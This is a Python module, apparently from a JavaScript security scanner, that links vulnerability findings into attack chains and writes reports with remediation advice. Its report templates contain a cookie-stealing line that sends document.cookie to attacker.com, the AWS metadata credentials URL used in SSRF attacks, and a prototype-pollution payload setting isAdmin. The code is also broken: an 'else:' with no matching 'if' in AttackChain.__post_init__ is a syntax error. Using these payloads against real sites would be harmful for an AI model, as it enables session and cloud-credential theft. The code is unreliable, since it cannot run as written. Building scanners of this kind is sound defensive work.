"""
Attack Chain Correlator (Phase 13)
===================================
Builds multi-step attack chains from individual findings.

Detects complex exploitation scenarios:
- DOM XSS → Cookie theft → CSRF → Account takeover
- SSRF → AWS metadata → Credential theft → Privilege escalation
- Prototype pollution → Auth bypass → Admin access
- Open redirect → OAuth token theft → Account hijacking
"""

import logging
from typing import List, Dict, Set, Any, Optional, Tuple
from dataclasses import dataclass, field
from enum import Enum
from jsanalyzer.core.finding import Finding, VulnerabilityType, Severity

logger = logging.getLogger(__name__)


class AttackPhase(Enum):
    """Phases in an attack chain."""
    INITIAL_COMPROMISE = "initial_compromise"      # Entry point (XSS, injection, etc.)
    PRIVILEGE_ESCALATION = "privilege_escalation"  # Gain higher privileges
    LATERAL_MOVEMENT = "lateral_movement"          # Access other resources
    DATA_EXFILTRATION = "data_exfiltration"        # Steal sensitive data
    PERSISTENCE = "persistence"                    # Maintain access
    IMPACT = "impact"                              # Final damage


@dataclass
class AttackStep:
    """Single step in an attack chain."""
    finding: Finding
    phase: AttackPhase
    prerequisites: List[str]  # What must come before this
    enables: List[str]        # What this step enables
    confidence: float
    description: str


@dataclass
class AttackChain:
    """Complete multi-step attack scenario."""
    chain_id: str
    title: str
    steps: List[AttackStep]
    total_severity: Severity
    combined_confidence: float
    business_impact: str
    remediation_priority: int  # 1=critical, 5=low
    estimated_bounty: Tuple[int, int]  # (min, max) in USD
    attack_scenario: str
    remediation: str
    
    def __post_init__(self):
        """Calculate chain properties."""
        if not self.combined_confidence:
            # Confidence decreases with chain length (each step adds uncertainty)
            base_confidence = sum(s.confidence for s in self.steps) / len(self.steps)
            # Multiply by chain length penalty: 0.9 for 2 steps, 0.8 for 3, etc.
            length_penalty = max(0.5, 1.0 - (len(self.steps) - 1) * 0.1)
            self.combined_confidence = base_confidence * length_penalty
        
        if not self.total_severity:
            # Chains are always more severe than individual findings
            severity_order = {
                Severity.CRITICAL: 5,
                Severity.HIGH: 4,
                Severity.MEDIUM: 3,
                Severity.LOW: 2,
                Severity.INFO: 1
            }
            max_severity = max((s.finding.severity for s in self.steps), key=lambda sev: severity_order.get(sev, 0))
            else:
                self.total_severity = max_severity


class AttackChainCorrelator:
    """
    Correlates individual findings into multi-step attack chains.
    
    Chain patterns:
    1. XSS → Cookie theft → Session hijacking
    2. XSS → CSRF token leak → CSRF attack
    3. SSRF → Metadata service → Credential leak
    4. Open redirect → OAuth callback → Token theft
    5. Prototype pollution → Auth bypass → Admin access
    6. Path traversal → Config file leak → Secret exposure
    7. IDOR → User data → Privacy breach
    8. GraphQL introspection → Query abuse → Data dump
    """
    
    def __init__(self):
        self._load_chain_patterns()
        
    def _load_chain_patterns(self):
        """Load attack chain pattern rules."""
        self.chain_patterns = {
            'xss_to_session_hijack': {
                'steps': [
                    VulnerabilityType.DOM_XSS,
                    'cookie_theft',
                    'session_hijack'
                ],
                'title': 'XSS → Cookie Theft → Account Takeover',
                'business_impact': 'Complete account compromise including admin accounts',
                'estimated_bounty': (1000, 10000),
                'remediation_priority': 1
            },
            'xss_to_csrf': {
                'steps': [
                    VulnerabilityType.DOM_XSS,
                    'csrf_token_leak',
                    VulnerabilityType.CSRF
                ],
                'title': 'XSS → CSRF Token Leak → CSRF Attack',
                'business_impact': 'Unauthorized actions on behalf of victim',
                'estimated_bounty': (500, 5000),
                'remediation_priority': 2
            },
            'ssrf_to_credentials': {
                'steps': [
                    VulnerabilityType.SSRF,
                    'metadata_access',
                    'credential_theft'
                ],
                'title': 'SSRF → AWS Metadata → IAM Credential Theft',
                'business_impact': 'Full AWS account compromise',
                'estimated_bounty': (5000, 50000),
                'remediation_priority': 1
            },
            'redirect_to_oauth_hijack': {
                'steps': [
                    VulnerabilityType.OPEN_REDIRECT,
                    'oauth_callback_hijack',
                    'token_theft'
                ],
                'title': 'Open Redirect → OAuth Callback Hijack → Token Theft',
                'business_impact': 'OAuth account takeover',
                'estimated_bounty': (1000, 15000),
                'remediation_priority': 1
            },
            'prototype_to_auth_bypass': {
                'steps': [
                    VulnerabilityType.PROTOTYPE_POLLUTION,
                    'auth_property_override',
                    VulnerabilityType.AUTH_BYPASS
                ],
                'title': 'Prototype Pollution → Auth Property Override → Admin Access',
                'business_impact': 'Privilege escalation to administrator',
                'estimated_bounty': (2000, 20000),
                'remediation_priority': 1
            },
            'path_traversal_to_secrets': {
                'steps': [
                    VulnerabilityType.PATH_TRAVERSAL,
                    'config_file_access',
                    VulnerabilityType.HARDCODED_SECRET
                ],
                'title': 'Path Traversal → Config Leak → API Key Exposure',
                'business_impact': 'Third-party service compromise',
                'estimated_bounty': (500, 10000),
                'remediation_priority': 2
            },
            'idor_to_privacy_breach': {
                'steps': [
                    VulnerabilityType.IDOR,
                    'user_data_access',
                    VulnerabilityType.SENSITIVE_DATA_EXPOSURE
                ],
                'title': 'IDOR → Bulk User Data Access → Privacy Breach',
                'business_impact': 'Mass PII exposure, GDPR violation',
                'estimated_bounty': (1000, 25000),
                'remediation_priority': 1
            },
            'graphql_to_data_dump': {
                'steps': [
                    VulnerabilityType.GRAPHQL_ISSUE,
                    'query_complexity_abuse',
                    'database_dump'
                ],
                'title': 'GraphQL Introspection → Query Abuse → Database Dump',
                'business_impact': 'Complete database exfiltration',
                'estimated_bounty': (3000, 30000),
                'remediation_priority': 1
            }
        }
    
    def correlate(self, findings: List[Finding]) -> List[AttackChain]:
        """
        Correlate findings into attack chains.
        
        Args:
            findings: List of individual vulnerability findings
            
        Returns:
            List of multi-step attack chains
        """
        chains = []
        
        # Filter out non-Finding objects (handle dicts from some detectors)
        findings = [f for f in findings if hasattr(f, 'vulnerability_type')]
        
        if not findings:
            return chains
        
        # Group findings by type for faster lookup
        findings_by_type = {}
        for finding in findings:
            vuln_type = finding.vulnerability_type
            if vuln_type not in findings_by_type:
                findings_by_type[vuln_type] = []
            findings_by_type[vuln_type].append(finding)
        
        # Detect XSS-based chains
        chains.extend(self._detect_xss_chains(findings_by_type))
        
        # Detect SSRF-based chains
        chains.extend(self._detect_ssrf_chains(findings_by_type))
        
        # Detect redirect-based chains
        chains.extend(self._detect_redirect_chains(findings_by_type))
        
        # Detect prototype pollution chains
        chains.extend(self._detect_prototype_chains(findings_by_type))
        
        # Detect IDOR chains
        chains.extend(self._detect_idor_chains(findings_by_type))
        
        # Detect GraphQL chains
        chains.extend(self._detect_graphql_chains(findings_by_type))
        
        # Sort by remediation priority and bounty potential
        chains.sort(key=lambda c: (c.remediation_priority, -c.estimated_bounty[1]))
        
        logger.info(f"Attack chain correlation: {len(chains)} multi-step chains detected")
        
        return chains
    
    def _detect_xss_chains(self, findings_by_type: Dict) -> List[AttackChain]:
        """Detect XSS-based attack chains."""
        chains = []
        
        xss_findings = (
            findings_by_type.get(VulnerabilityType.DOM_XSS, []) +
            findings_by_type.get(VulnerabilityType.REFLECTED_XSS, []) +
            findings_by_type.get(VulnerabilityType.STORED_XSS, [])
        )
        
        if not xss_findings:
            return chains
        
        # Check if cookies are accessible (no HttpOnly)
        has_cookie_access = any(
            finding.metadata and not finding.metadata.get('httponly_cookies', True)
            for finding in findings_by_type.get(VulnerabilityType.INFO_DISCLOSURE, [])
        )
        
        # Check for CSRF vulnerabilities
        has_csrf = bool(findings_by_type.get(VulnerabilityType.CSRF, []))
        
        for xss in xss_findings:
            # XSS → Cookie theft → Session hijack chain
            if has_cookie_access or 'cookie' in xss.description.lower():
                steps = [
                    AttackStep(
                        finding=xss,
                        phase=AttackPhase.INITIAL_COMPROMISE,
                        prerequisites=[],
                        enables=['cookie_theft', 'csrf_token_leak'],
                        confidence=xss.metadata.get('confidence', 0.8),
                        description='Execute JavaScript in victim browser via XSS'
                    ),
                    AttackStep(
                        finding=xss,  # Reuse, adding cookies as metadata
                        phase=AttackPhase.DATA_EXFILTRATION,
                        prerequisites=['xss'],
                        enables=['session_hijack'],
                        confidence=0.9,
                        description='Steal session cookies: document.cookie → attacker server'
                    ),
                    AttackStep(
                        finding=xss,
                        phase=AttackPhase.IMPACT,
                        prerequisites=['cookie_theft'],
                        enables=[],
                        confidence=0.95,
                        description='Replay stolen cookies → Full account takeover'
                    )
                ]
                
                chain = AttackChain(
                    chain_id=f'xss_session_{xss.location.file_path}_{xss.location.line_start}',
                    title='XSS → Cookie Theft → Account Takeover',
                    steps=steps,
                    total_severity=Severity.CRITICAL,
                    combined_confidence=0.0,  # Will be calculated
                    business_impact='Complete account compromise including admin accounts',
                    remediation_priority=1,
                    estimated_bounty=(1000, 10000),
                    attack_scenario=(
                        '**Attack Flow:**\n\n'
                        f'1. **XSS Injection** ({xss.location.file_path}:{xss.location.line_start})\n'
                        f'   Payload: `{xss.location.code_snippet[:100] if xss.location.code_snippet else "N/A"}`\n\n'
                        '2. **Cookie Exfiltration**\n'
                        '   ```javascript\n'
                        '   fetch("https://attacker.com/steal?c=" + document.cookie)\n'
                        '   ```\n\n'
                        '3. **Session Replay**\n'
                        '   Attacker uses stolen cookies in browser → Full access to victim account\n\n'
                        '**Why Critical**: Even admin accounts compromised if they visit malicious link.'
                    ),
                    remediation=(
                        '**Priority Actions:**\n\n'
                        f'1. Fix XSS: Sanitize user input in `{xss.location.file_path}`\n'
                        '2. Set HttpOnly flag on session cookies → Prevents JS access\n'
                        '3. Implement Content-Security-Policy header\n'
                        '4. Use SameSite=Strict cookie attribute'
                    )
                )
                
                chains.append(chain)
            
            # XSS → CSRF token leak → CSRF attack chain
            if has_csrf:
                csrf_findings = findings_by_type[VulnerabilityType.CSRF]
                for csrf in csrf_findings:
                    steps = [
                        AttackStep(
                            finding=xss,
                            phase=AttackPhase.INITIAL_COMPROMISE,
                            prerequisites=[],
                            enables=['csrf_token_leak'],
                            confidence=xss.metadata.get('confidence', 0.8),
                            description='Execute JavaScript to extract CSRF token from DOM'
                        ),
                        AttackStep(
                            finding=csrf,
                            phase=AttackPhase.IMPACT,
                            prerequisites=['csrf_token_leak'],
                            enables=[],
                            confidence=csrf.metadata.get('confidence', 0.7),
                            description='Use leaked token to forge authenticated requests'
                        )
                    ]
                    
                    chain = AttackChain(
                        chain_id=f'xss_csrf_{xss.location.file_path}_{csrf.location.file_path}',
                        title='XSS → CSRF Token Leak → Forged Requests',
                        steps=steps,
                        total_severity=Severity.CRITICAL,
                        combined_confidence=0.0,
                        business_impact='Unauthorized actions (money transfer, password change, etc.)',
                        remediation_priority=2,
                        estimated_bounty=(500, 5000),
                        attack_scenario=(
                            '**Attack Flow:**\n\n'
                            '1. XSS extracts CSRF token from hidden form field\n'
                            '2. Sends token to attacker via XHR\n'
                            '3. Attacker crafts POST request with valid token\n'
                            '4. Victim executes unauthorized action'
                        ),
                        remediation=(
                            '1. Fix XSS vulnerability\n'
                            '2. Use SameSite cookies for CSRF protection\n'
                            '3. Implement double-submit cookie pattern'
                        )
                    )
                    
                    chains.append(chain)
        
        return chains
    
    def _detect_ssrf_chains(self, findings_by_type: Dict) -> List[AttackChain]:
        """Detect SSRF-based attack chains."""
        chains = []
        
        ssrf_findings = findings_by_type.get(VulnerabilityType.SSRF, [])
        
        for ssrf in ssrf_findings:
            # SSRF → AWS metadata → Credential theft
            if 'aws' in ssrf.description.lower() or 'metadata' in ssrf.description.lower():
                steps = [
                    AttackStep(
                        finding=ssrf,
                        phase=AttackPhase.INITIAL_COMPROMISE,
                        prerequisites=[],
                        enables=['metadata_access'],
                        confidence=ssrf.metadata.get('confidence', 0.8),
                        description='Access AWS metadata service via SSRF'
                    ),
                    AttackStep(
                        finding=ssrf,
                        phase=AttackPhase.PRIVILEGE_ESCALATION,
                        prerequisites=['ssrf'],
                        enables=['credential_theft'],
                        confidence=0.9,
                        description='Fetch IAM credentials from metadata endpoint'
                    ),
                    AttackStep(
                        finding=ssrf,
                        phase=AttackPhase.IMPACT,
                        prerequisites=['credential_theft'],
                        enables=[],
                        confidence=0.95,
                        description='Use IAM credentials → Full AWS account access'
                    )
                ]
                
                chain = AttackChain(
                    chain_id=f'ssrf_aws_{ssrf.location.file_path}_{ssrf.location.line_start}',
                    title='SSRF → AWS Metadata → IAM Credential Theft',
                    steps=steps,
                    total_severity=Severity.CRITICAL,
                    combined_confidence=0.0,
                    business_impact='Complete AWS infrastructure compromise',
                    remediation_priority=1,
                    estimated_bounty=(5000, 50000),
                    attack_scenario=(
                        '**Attack Flow:**\n\n'
                        '1. **SSRF Trigger**: Provide URL `http://169.254.169.254/latest/meta-data/iam/security-credentials/`\n'
                        '2. **Metadata Access**: Server fetches IAM role credentials\n'
                        '3. **Credential Leak**: Response contains AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY\n'
                        '4. **Full Compromise**: Attacker uses credentials → S3 access, EC2 control, database access\n\n'
                        '**Real-World Impact**: This is a $10K-$50K bug on Capital One scale.'
                    ),
                    remediation=(
                        '**Critical Actions:**\n\n'
                        '1. Whitelist allowed domains for fetch/axios calls\n'
                        '2. Block access to 169.254.169.254 at network level\n'
                        '3. Use IMDSv2 (requires token) for EC2 metadata access\n'
                        '4. Implement strict URL validation'
                    )
                )
                
                chains.append(chain)
        
        return chains
    
    def _detect_redirect_chains(self, findings_by_type: Dict) -> List[AttackChain]:
        """Detect open redirect-based chains."""
        chains = []
        
        redirect_findings = findings_by_type.get(VulnerabilityType.OPEN_REDIRECT, [])
        # Use JWT_VULNERABILITY instead of OAUTH_VULNERABILITY
        oauth_findings = findings_by_type.get(VulnerabilityType.JWT_VULNERABILITY, [])
        
        if redirect_findings and oauth_findings:
            for redirect in redirect_findings:
                for oauth in oauth_findings:
                    chain = AttackChain(
                        chain_id=f'redirect_oauth_{redirect.location.file_path}',
                        title='Open Redirect → OAuth Token Theft',
                        steps=[
                            AttackStep(
                                finding=redirect,
                                phase=AttackPhase.INITIAL_COMPROMISE,
                                prerequisites=[],
                                enables=['oauth_hijack'],
                                confidence=redirect.metadata.get('confidence', 0.75),
                                description='Hijack OAuth callback URL via open redirect'
                            ),
                            AttackStep(
                                finding=oauth,
                                phase=AttackPhase.IMPACT,
                                prerequisites=['redirect'],
                                enables=[],
                                confidence=0.85,
                                description='Steal OAuth access token from redirected URL'
                            )
                        ],
                        total_severity=Severity.CRITICAL,
                        combined_confidence=0.0,
                        business_impact='OAuth account takeover (SSO compromise)',
                        remediation_priority=1,
                        estimated_bounty=(1000, 15000),
                        attack_scenario='OAuth flow redirected to attacker domain → Token leaked in URL fragment',
                        remediation='Whitelist OAuth callback URLs, validate redirect parameter'
                    )
                    chains.append(chain)
        
        return chains
    
    def _detect_prototype_chains(self, findings_by_type: Dict) -> List[AttackChain]:
        """Detect prototype pollution-based chains."""
        chains = []
        
        proto_findings = findings_by_type.get(VulnerabilityType.PROTOTYPE_POLLUTION, [])
        auth_findings = findings_by_type.get(VulnerabilityType.AUTH_BYPASS, [])
        
        if proto_findings and auth_findings:
            for proto in proto_findings:
                for auth in auth_findings:
                    chain = AttackChain(
                        chain_id=f'proto_auth_{proto.location.file_path}',
                        title='Prototype Pollution → Auth Bypass → Admin Access',
                        steps=[
                            AttackStep(
                                finding=proto,
                                phase=AttackPhase.INITIAL_COMPROMISE,
                                prerequisites=[],
                                enables=['auth_override'],
                                confidence=proto.metadata.get('confidence', 0.8),
                                description='Pollute Object.prototype with isAdmin property'
                            ),
                            AttackStep(
                                finding=auth,
                                phase=AttackPhase.PRIVILEGE_ESCALATION,
                                prerequisites=['proto_pollution'],
                                enables=[],
                                confidence=0.8,
                                description='Auth check reads polluted property → Bypass'
                            )
                        ],
                        total_severity=Severity.CRITICAL,
                        combined_confidence=0.0,
                        business_impact='Unauthenticated admin access',
                        remediation_priority=1,
                        estimated_bounty=(2000, 20000),
                        attack_scenario='Pollute __proto__.isAdmin=true → All objects inherit → Auth bypass',
                        remediation='Use Object.create(null) for security checks, validate prototype chain'
                    )
                    chains.append(chain)
        
        return chains
    
    def _detect_idor_chains(self, findings_by_type: Dict) -> List[AttackChain]:
        """Detect IDOR-based data exfiltration chains."""
        chains = []
        
        idor_findings = findings_by_type.get(VulnerabilityType.IDOR, [])
        
        for idor in idor_findings:
            # IDOR → Mass user enumeration → Privacy breach
            chain = AttackChain(
                chain_id=f'idor_breach_{idor.location.file_path}',
                title='IDOR → Bulk User Data Access → Privacy Breach',
                steps=[
                    AttackStep(
                        finding=idor,
                        phase=AttackPhase.INITIAL_COMPROMISE,
                        prerequisites=[],
                        enables=['user_enumeration'],
                        confidence=idor.metadata.get('confidence', 0.75),
                        description='Enumerate user IDs without authorization check'
                    ),
                    AttackStep(
                        finding=idor,
                        phase=AttackPhase.DATA_EXFILTRATION,
                        prerequisites=['idor'],
                        enables=[],
                        confidence=0.9,
                        description='Script automated access to all user records'
                    )
                ],
                total_severity=Severity.CRITICAL,
                combined_confidence=0.0,
                business_impact='Mass PII exposure, GDPR violation ($$$$ fines)',
                remediation_priority=1,
                estimated_bounty=(1000, 25000),
                attack_scenario='Loop userId 1..100000 → Download all user profiles → Sell on dark web',
                remediation='Implement authorization check per resource access'
            )
            chains.append(chain)
        
        return chains
    
    def _detect_graphql_chains(self, findings_by_type: Dict) -> List[AttackChain]:
        """Detect GraphQL-based chains."""
        chains = []
        
        graphql_findings = findings_by_type.get(VulnerabilityType.GRAPHQL_ISSUE, [])
        
        for gql in graphql_findings:
            if 'introspection' in gql.title.lower():
                chain = AttackChain(
                    chain_id=f'graphql_dump_{gql.location.file_path}',
                    title='GraphQL Introspection → Query Abuse → Database Dump',
                    steps=[
                        AttackStep(
                            finding=gql,
                            phase=AttackPhase.INITIAL_COMPROMISE,
                            prerequisites=[],
                            enables=['schema_discovery'],
                            confidence=gql.metadata.get('confidence', 0.85),
                            description='Use introspection to map entire database schema'
                        ),
                        AttackStep(
                            finding=gql,
                            phase=AttackPhase.DATA_EXFILTRATION,
                            prerequisites=['introspection'],
                            enables=[],
                            confidence=0.9,
                            description='Craft deep nested queries → Dump all tables'
                        )
                    ],
                    total_severity=Severity.CRITICAL,
                    combined_confidence=0.0,
                    business_impact='Complete database exfiltration',
                    remediation_priority=1,
                    estimated_bounty=(3000, 30000),
                    attack_scenario='Introspection reveals schema → Nested query bypasses pagination → Full DB dump',
                    remediation='Disable introspection in production, implement query depth limits'
                )
                chains.append(chain)
        
        return chains
